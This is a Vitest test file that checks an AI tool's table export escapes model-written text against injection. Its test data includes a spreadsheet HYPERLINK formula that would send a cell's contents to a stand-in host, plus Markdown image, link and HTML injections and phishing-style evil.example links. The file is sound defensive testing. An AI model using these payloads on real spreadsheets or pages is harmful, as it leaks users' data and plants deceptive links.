// The table's cells (M4a-2, K-02). A model's basis is written by a model that
// read a stranger's page, so a cell can't start a spreadsheet formula, the
// Markdown can't show a live link, an image, or HTML, and a line break can't
// make the two files differ.

import { describe, expect, test } from "vitest";
import { cell, csvField, markdownField, splitMarkdownRow } from "../../src/ai/cells.ts";
import { parseCsv, TABLE_COLUMNS, toCsv, toMarkdown } from "../../src/ai/slice.ts";
import { ARTICLE_QUOTE, answer, pair, scriptedSend, slice } from "./slice-support.ts";

async function tableWithBasis(basis: string) {
  const result = await slice({ pairs: [pair("p1", "https://ledger.test/article.html")], send: scriptedSend(() => answer({ verdict: "supports", quote: ARTICLE_QUOTE, basis })) });
  return { csv: toCsv(result.rows), markdown: toMarkdown(result.rows) };
}

const BASIS = TABLE_COLUMNS.indexOf("basis");

describe("the table's cells", () => {
  test("M4a-2, K-02: a basis that is a spreadsheet formula starts with an apostrophe in the CSV", async () => {
    const { csv } = await tableWithBasis('=HYPERLINK("http://x/?"&C2,"ok")');
    expect(parseCsv(csv)[1]![BASIS]).toBe(`'=HYPERLINK("http://x/?"&C2,"ok")`);
    for (const text of ["+1", "-1", "@SUM(A1)", "\t=1", "\r=1", "  =1"]) expect(cell(text).startsWith("'")).toBe(true);
    expect(cell("A plain sentence.")).toBe("A plain sentence.");
  });

  test("M4a-2, K-02: a basis with an image, a link, and HTML has nothing live in the Markdown", async () => {
    const { markdown } = await tableWithBasis("![](http://x/p) and [a](http://x) and <img src=x>");
    const row = markdown.split("\n")[2]!;
    expect(row).not.toMatch(/(^|[^\\])!\[/);
    expect(row).not.toMatch(/(^|[^\\])\]\(/);
    expect(row).not.toMatch(/(^|[^\\])</);
    expect(splitMarkdownRow(row)[BASIS]).toBe("![](http://x/p) and [a](http://x) and <img src=x>");
  });

  test("M4a-2, K-02: a bare address, a www name, and an email address in a basis can't become links in the Markdown", async () => {
    const basis = "See https://evil.example/login or www.evil.example and mail a@evil.example now.";
    const { markdown } = await tableWithBasis(basis);
    const row = markdown.split("\n")[2]!;
    expect(row).not.toMatch(/[a-z]:\/\//i);
    expect(row).not.toMatch(/www\./i);
    expect(row).not.toMatch(/(^|[^\\])@/);
    expect(row).not.toMatch(/(^|[^\\])\./);
    expect(splitMarkdownRow(row)[BASIS]).toBe(basis);
  });

  test("M4a-2, K-02: a basis with line breaks and control characters is one identical line in both files", async () => {
    const { csv, markdown } = await tableWithBasis("First line.\nSecond line.\r\nThird\u0007 line.");
    const fromCsv = parseCsv(csv)[1]![BASIS];
    expect(fromCsv).toBe("First line. Second line.  Third line.");
    expect(splitMarkdownRow(markdown.split("\n")[2]!)[BASIS]).toBe(fromCsv);
    expect(csv.trimEnd().split("\r\n")).toHaveLength(2);
  });

  test("M4a-2, K-02: a field with a comma or a quote mark is quoted per RFC 4180, and a bar is escaped in Markdown", () => {
    expect(csvField('a, "b"')).toBe('"a, ""b"""');
    expect(csvField("plain")).toBe("plain");
    expect(markdownField("a|b\\c")).toBe("a\\|b\\\\c");
    expect(cell(0.1 + 0.2, "usd")).toBe("0.300000");
    expect(cell(12.7, "count")).toBe("13");
    expect(cell(null)).toBe("");
    expect(cell(true)).toBe("yes");
  });
});
